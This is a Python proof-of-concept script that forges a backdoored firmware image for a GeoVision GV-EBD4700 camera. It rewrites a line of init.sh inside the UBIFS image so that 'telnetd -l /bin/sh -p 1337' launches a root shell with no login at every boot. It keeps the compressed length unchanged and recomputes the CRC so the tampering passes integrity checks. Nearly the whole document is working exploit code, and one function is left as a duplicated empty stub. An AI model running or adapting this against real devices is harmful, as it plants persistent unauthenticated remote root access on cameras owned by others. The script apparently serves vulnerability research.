#!/usr/bin/env python3
"""Forge a backdoored program.bin (UBI/UBIFS "program" volume) for GeoVision GV-EBD4700 B04-10.

usage: forge_program_bin.py <vendor program.bin> <vendor init.sh> <out program.bin> [--check]

The vendor rootfs volume is UBIFS on UBI. UBIFS stores every 4096-byte file block in one
data node [48-byte header | LZO stream] (header: common header 24 bytes, key 16, size u32,
compr u16, plaintext_size u16; the compressed size is ch.len - 48). The node for block 0 of
/program/bin/init.sh is rewritten in place:
  * the unconditional line 19  "echo /sbin/mdev > /proc/sys/kernel/hotplug"  (42 chars)
    is replaced by a same-length line "telnetd -l /bin/sh -p 1337 ; #B04-10-PWNED"
    (a root shell without login, started at every boot from the flashed rootfs);
  * the block is compressed again with LZO1X. The script searches whitespace variants of
    the backdoor line until the new stream has exactly the original length, so the node
    keeps its on-flash length, which the UBIFS index records. Only the node CRC
    (ch.crc = CRC32 of bytes 8..ch.len, stored without the final inversion) is recomputed.
No other byte of the image changes, so every other integrity structure (UBI headers,
UBIFS index, LPT, inode node) stays consistent. No key, nonce or vendor secret is needed:
this is exactly what an attacker does before recomputing the MD5 lines of VERSION.
"""
import ctypes
import hashlib
import itertools
import string
import struct
import sys
import zlib

_lzo = ctypes.CDLL("liblzo2.so.2")   # native LZO2 (same lzo1x_1_compress the Linux UBIFS driver uses)
from lzallright import LZOCompressor  # noqa: E402  (pure Python LZO1X decompressor)
WRK = ctypes.create_string_buffer(16 << 20)


def lzo1x_999_compress(data):
    out = ctypes.create_string_buffer(len(data) + len(data) // 8 + 64 + 3)
    out_len = ctypes.c_size_t(len(out))
    rc = _lzo.lzo1x_999_compress(data, len(data), out, ctypes.byref(out_len), WRK)
    if rc != 0:
        raise SystemExit("lzo1x_999_compress failed: %d" % rc)
    return out.raw[:out_len.value]


def lzo1x_1_compress(data):
    out = ctypes.create_string_buffer(len(data) + len(data) // 8 + 64 + 3)
    out_len = ctypes.c_size_t(len(out))
    rc = _lzo.lzo1x_1_compress(data, len(data), out, ctypes.byref(out_len), WRK)
    if rc != 0:
        raise SystemExit("lzo1x_1_compress failed: %d" % rc)
    return out.raw[:out_len.value]

PEB = 131072
LEB = 126976
UBIFS_NODE_MAGIC = b"\x31\x18\x10\x06"   # UBIFS_NODE_MAGIC 0x06101831, little endian
UBIFS_DATA_NODE = 1                      # on-flash node type of a data node
UBIFS_COMPR_LZO = 1
UBIFS_COMPR_ZLIB = 2
NODE_HDR = 48                            # sizeof(struct ubifs_data_node)
OLD_LINE = b"echo /sbin/mdev > /proc/sys/kernel/hotplug\n"
BASE = [b"telnetd", b"-l", b"/bin/sh", b"-p", b"1337"]
assert len(b" ".join(BASE) + b" ; #B04-10-PWNED\n") == len(OLD_LINE)


def md5(b):
    return hashlib.md5(b).hexdigest()


def node_crc(node, nlen):
    """stored on flash without the final inversion, i.e. the raw CRC32 register"""
    return zlib.crc32(node[8:nlen]) ^ 0xFFFFFFFF


def lebs(image):
    """return {lnum: (peb_index, leb_data)} for UBI volume 0"""
    out = {}
    for peb in range(len(image) // PEB):
        ec = image[peb * PEB:peb * PEB + 64]
        if ec[:4] != b"UBI#":
            continue
        vid_off, data_off = struct.unpack(">II", ec[16:24])
        vid = image[peb * PEB + vid_off:peb * PEB + vid_off + 80]
        if vid[:4] != b"UBI!":
            continue
        vol_id, lnum = struct.unpack(">II", vid[8:16])
        if vol_id != 0:
            continue
        assert data_off == 4096 and (peb * PEB + PEB) <= len(image)
        assert lnum not in out
        out[lnum] = (peb, image[peb * PEB + data_off:peb * PEB + PEB])
    return out


def iter_data_nodes(leb_data):
    """walk the node chain that starts at offset 0 of a LEB; yield (offset, node_len) of data nodes"""
    pos = 0
    while pos + 24 <= LEB:
        if leb_data[pos:pos + 4] != UBIFS_NODE_MAGIC:
            break
        nlen = struct.unpack("<I", leb_data[pos + 16:pos + 20])[0]
        if not 24 <= nlen <= LEB - pos:
            break
        if leb_data[pos + 20] == UBIFS_DATA_NODE:
            yield pos, nlen
        pos = (pos + nlen + 7) & ~7


def fields(data, off):
    size, compr = struct.unpack("<IH", data[off + 40:off + 46])
    return size, compr


def decompress(compr, blob, size):
    if compr == 0:
        return blob[:size]
    if compr == UBIFS_COMPR_LZO:
        return LZOCompressor.decompress(blob, output_size_hint=size)
    if compr == UBIFS_COMPR_ZLIB:
        return zlib.decompress(blob, -15)
    return b"!unsupported compr %d" % compr


def compress(compr, data):
    if compr == UBIFS_COMPR_LZO:
        return lzo1x_999_compress(data)
    if compr == UBIFS_COMPR_ZLIB:
        best = None
        for level in (9, 8, 7, 6):
            c = zlib.compressobj(level, zlib.DEFLATED, -15, 9, zlib.Z_DEFAULT_STRATEGY)
            out = c.compress(data) + c.flush()
            if best is None or len(out) < len(best):
                best = out
        return best
    raise SystemExit("unsupported compressor %d" % compr)


def backdoor_lines():
    """semantically identical variants of the backdoor line, all 42 characters:
    the 6 free spaces are distributed over the 7 gaps and the comment gets a varying last char."""
PREFIX = b"telnetd -l /bin/sh -p 1337 ; #"          # the backdoor command, then a comment marker


def backdoor_lines(block):
    """backdoor lines of the same length as OLD_LINE: the telnetd command followed by a
    comment whose text is drawn from the vendor script itself (so the LZO stream can keep
    its original length)"""
    pad_len = len(OLD_LINE) - 1 - len(PREFIX)
    seen = set()
    cands = []
    for i in range(len(block) - pad_len):
        s = block[i:i + pad_len]
        if b"\n" in s or s in seen:
            continue
        seen.add(s)
        cands.append(s)
    # prefer pads starting with an identification marker, then vendor text
    marker = b"B04-10-PWNED"
    ordered = [marker + c[:pad_len - len(marker)] for c in cands] + \
              [marker[:k] + b" " * (pad_len - k) for k in range(0, pad_len)] + cands
    for pad in ordered:
        line = PREFIX + pad[:pad_len] + b"\n"
        assert len(line) == len(OLD_LINE)
        yield line


def forge(image, init_sh, verbose=True):
    mapping = lebs(image)
    stats = {"nodes": 0, "compr": {}, "crc_ok": 0}
    found = []
    for lnum, (peb, data) in sorted(mapping.items()):
        for off, nlen in iter_data_nodes(data):
            stats["nodes"] += 1
            size, compr = fields(data, off)
            stats["compr"][compr] = stats["compr"].get(compr, 0) + 1
            stored = struct.unpack("<I", data[off + 4:off + 8])[0]
            stats["crc_ok"] += stored == node_crc(data[off:off + nlen], nlen)
            if size != min(4096, len(init_sh)):
                continue
            raw = decompress(compr, data[off + NODE_HDR:off + nlen], size)
            if raw == init_sh[:size]:
                found.append((lnum, peb, off, nlen, size, compr, data))
    if len(found) != 1:
        raise SystemExit("expected exactly one data node for init.sh block 0, found %d" % len(found))
    lnum, peb, off, nlen, size, compr, leb_data = found[0]
    csize = nlen - NODE_HDR
    at = init_sh.find(OLD_LINE)
    assert init_sh.count(OLD_LINE) == 1 and 0 <= at <= size - len(OLD_LINE), "vendor line not in block 0"
    new_line, new = None, None
    tried = 0
    lengths = {}
    vendor_block = init_sh[:size]
    if verbose:
        print("vendor stream reproduced by %s: %s (%d bytes)"
              % ("lzo1x_999_compress" if compr == UBIFS_COMPR_LZO else "zlib",
                 compress(compr, vendor_block) == leb_data[off + NODE_HDR:off + nlen], csize))
    for cand in backdoor_lines(vendor_block):
        tried += 1
        block = vendor_block[:at] + cand + vendor_block[at + len(OLD_LINE):]
        out = compress(compr, block)
        lengths[len(out)] = lengths.get(len(out), 0) + 1
        if len(out) == csize:
            new_line, new = cand, out
            break
        if tried >= 6000:
            break
    if verbose:
        print("compressed lengths seen over %d variants: %s" % (tried, sorted(lengths.items())))
    if verbose:
        print("UBI volume 0: %d LEBs; UBIFS data nodes walked: %d (compressors %s, %d with a valid CRC)"
              % (len(mapping), stats["nodes"], stats["compr"], stats["crc_ok"]))
        print("init.sh block 0: LEB %d (PEB %d), LEB offset 0x%x, file offset 0x%x, node len %d, "
              "compr %d, stream len %d, size %d"
              % (lnum, peb, off, peb * PEB + 4096 + off, nlen, compr, csize, size))
        print("vendor   line: %r" % OLD_LINE.rstrip().decode())
        print("backdoor line: %r (exact stream length found after %d variants: %s)"
              % ((new_line or b"?").rstrip().decode(), tried, new_line is not None))
    if new is None:
        raise SystemExit("no whitespace variant reproduces the original stream length")
    image = bytearray(image)
    start = peb * PEB + 4096 + off
    node = bytearray(image[start:start + nlen])
    node[NODE_HDR:] = new
    node[4:8] = struct.pack("<I", node_crc(node, nlen))
    image[start:start + nlen] = node
    return bytes(image), dict(leb=lnum, peb=peb, off=off, nlen=nlen, csize=csize, compr=compr,
                              file_off=start, line=new_line)


def reparse(image, info):
    """locate the node again in an image and return (len ok, size ok, crc ok, block bytes)"""
    data = lebs(image)[info["leb"]][1]
    for off, nlen in iter_data_nodes(data):
        if off == info["off"]:
            size, compr = fields(data, off)
            blk = decompress(compr, data[off + NODE_HDR:off + nlen], size)
            return (nlen == info["nlen"], size == len(blk),
                    struct.unpack("<I", data[off + 4:off + 8])[0] == node_crc(data[off:off + nlen], nlen),
                    blk)
    return None


if __name__ == "__main__":
    src, init_sh_path, dst = sys.argv[1:4]
    raw = open(src, "rb").read()
    init_sh = open(init_sh_path, "rb").read()
    out, info = forge(raw, init_sh)
    open(dst, "wb").write(out)
    diff = [i for i in range(len(raw)) if raw[i] != out[i]]
    print("bytes changed in program.bin: %d, file offsets 0x%x..0x%x (inside PEB %d)" % (
        len(diff), diff[0], diff[-1], info["peb"]))
    print("vendor  program.bin md5 %s (%d bytes)" % (md5(raw), len(raw)))
    print("forged  program.bin md5 %s (%d bytes)" % (md5(out), len(out)))
    if "--check" in sys.argv[4:]:
        chk = reparse(out, info)
        print("re-parse of the forged node: len ok=%s size ok=%s crc ok=%s backdoor line present=%s vendor line gone=%s"
              % (chk[0], chk[1], chk[2], info["line"] in chk[3], OLD_LINE not in chk[3]))
